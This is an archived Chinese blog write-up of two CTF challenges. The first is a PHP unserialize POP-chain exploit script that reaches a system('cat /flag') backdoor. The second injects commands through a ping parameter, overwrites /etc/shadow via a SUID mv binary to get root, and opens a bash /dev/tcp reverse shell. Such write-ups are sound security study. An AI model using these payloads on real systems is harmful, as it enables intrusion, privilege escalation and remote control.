---
title: 星途ctf2025
author: Rufeii
blog_name: Rufeii
blog_url: https://rufeii.github.io/
source_url: https://rufeii.github.io/2025/10/26/%E6%98%9F%E9%80%94ctf2025
published_at: '2025-10-26'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 突然感觉这个比赛考的东西挺好的，但是在打的时候太心急了！ 前面的链子挺简单的就不分析了，关键是如何去触发backdoor这个方法？ 分链子打法加&引用 所谓分链子就是链子一分为二呗，引用就是共享同一内存，这意味着，只要内存发生变化，&引用也会发生变化
  exp 那么主要有两个疑问： 1.在触发toString方法的时候为...
license: 版权归原作者所有
content_hash: sha256:0f441913635607434b166ba094e4b95a98f4309672b2053b6e46a91c726691c2
---

> **原文标题**：星途ctf2025
> **作者 / 博客**：Rufeii（[Rufeii](https://rufeii.github.io/)）
> **原文链接**：<https://rufeii.github.io/2025/10/26/%E6%98%9F%E9%80%94ctf2025>
> **发布日期**：2025-10-26 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 写在前面

突然感觉这个比赛考的东西挺好的，但是在打的时候太心急了！

## ezphp

```php
<?php
header("Content-type:text/html;charset=utf-8");
class Mason {
    public $qwe;
    public $bro;

    public function __wakeup() {
        $temp=$this->bro;
        $temp();
    }

    public function __construct() {
        $this->qwe = "123456";
        $this->bro = "123456";

    }
}

class Ethan{

    public $aer;
    public $asd;

    public function __invoke() {
        serialize($this->asd);
    }

    public function __construct() {
        $this->aer = "123456";
        $this->asd = "123456";

    }
}

class Chloe{
    public $power;
    public $dfg;
    public $hjk;

    public $say;

    public $fn;

    public function __construct() {
        $this->hjk = "123456";
        $this->dfg = "123456";
        $this->power = "123456";
        $this->say = "I want sleep";

    }

    public function __sleep() {
        print $this->say;
        return $this->power->hello;

    }

    public function __toString()
    {
        $this->fu =new class() {
            public $parent;

            public function __construct() {
                $this->parent = "123456";
            }
            public function backdoor(){
                system("cat /flag");
            }

        };

        return "I want sleep";
    }

}

class Grace {

    public $ou;

    public function __construct() {
        $this->ou = "123456";
    }

    public function __get($good) {
        $temp = $this->ou;
        $temp();
    }
}

if (isset($_GET['hjkl'])) {
    $hjkl = $_GET['hjkl'];
    unserialize($hjkl);
}else {
    highlight_file('index.php');
}
```

前面的链子挺简单的就不分析了，关键是如何去触发backdoor这个方法？

**分链子打法加&引用**

所谓分链子就是链子一分为二呗，引用就是共享同一内存，这意味着，只要内存发生变化，&引用也会发生变化

**exp**

```php
<?php
class Mason {
    public $bro;
}

class Ethan{
    public $asd;
}

class Chloe{
    public $power;
    public $say;
}

class Grace {
    public $ou;
}
$a = new Mason();
$b = new Ethan();
$c = new Chloe();
$c2 = new Chloe();
$d = new Grace();
$a->bro = $b;
$b->asd = $c;
$c->say = $c2;
$c->power = $d;
$d->ou = [&$c2->fu,'backdoor'];     //callable的形式去调用对象的方法
$ser = serialize($a);
echo $ser;
var_dump(unserialize($ser));
```

那么主要有两个疑问：

1.在触发`__toString`方法的时候为什么还要多创建一个`$c2 = new Chloe();`对象？

2.为什么在创建数组callable的时候第一个元素要加上&？

对于第一个这就是我说的分链子，是为了让链子的结构更分明！那为什么要加&呢？

这其实是一个**先后顺序**的问题！假设没有这个&`$d->ou = [$c2->fu,'backdoor'];`你这个的第一个元素就是null，有&这个那么就是第一个元素与`$c2->fu`共享同一内存地址，那么在序列化的时候就是&null，但是在反序列化之后会触发`__toString`从而实现`$c2->fu`就是一个对象了！

```tex
考点：1，分链子 2，callable 3，引用内存共享
```

## 超级ping

![](./images/01.webp)

直接就有shell了！那会不会是没权限呢？

```bash
find / -type f -name "fl*"
```

找了似乎没有，那只能考虑在当前用户没有权限的目录下了

```tex
drwx------   1 root root 4096 Oct 21 06:33 root
```

果然这个目录就只给了文件所有者权限

尝试suid提权

```bash
find / -perm -4000 -type f 2>/dev/null

/usr/bin/umount
/usr/bin/passwd
/usr/bin/su
/usr/bin/mv
/usr/bin/gpasswd
/usr/bin/chsh
/usr/bin/mount
/usr/bin/newgrp
/usr/bin/chfn
/usr/bin/sudo
```

利用mv提权：构造恶意文件，然后mv移动污染/etc/shadow(这是存储用户密码的地方)

构造加盐加密的密码：

```bash
openssl passwd -1 -salt flag root
openssl passwd：openssl 工具中用于生成密码哈希的子命令
-1：指定使用 MD5 算法来生成哈希，这是 Linux 系统中常见且兼容的格式（通常以 $1$ 开头）
#$1$flag$Qiv1fGuuojJhoMNhwWehP.
最终要写的：root:$1$flag$Qiv1fGuuojJhoMNhwWehP.:18000:0:99999:7:::
```

写入文件（寻找可写目录）：

![](./images/01.webp)

```tex
?host=127.0.0.1;echo 'root:$1$flag$Qiv1fGuuojJhoMNhwWehP.:18000:0:99999:7:::' > /home/ctfuser/txt

?host=127.0.0.1;/usr/bin/mv /home/ctfuser/txt /etc/shadow

?host=127.0.0.1;bash -c "bash -i >&/dev/tcp/ip/port 0>&1"
```

![](./images/02.webp)

```tex
考点：suid mv提权
```

还有一题比赛时没看就懒得写了！
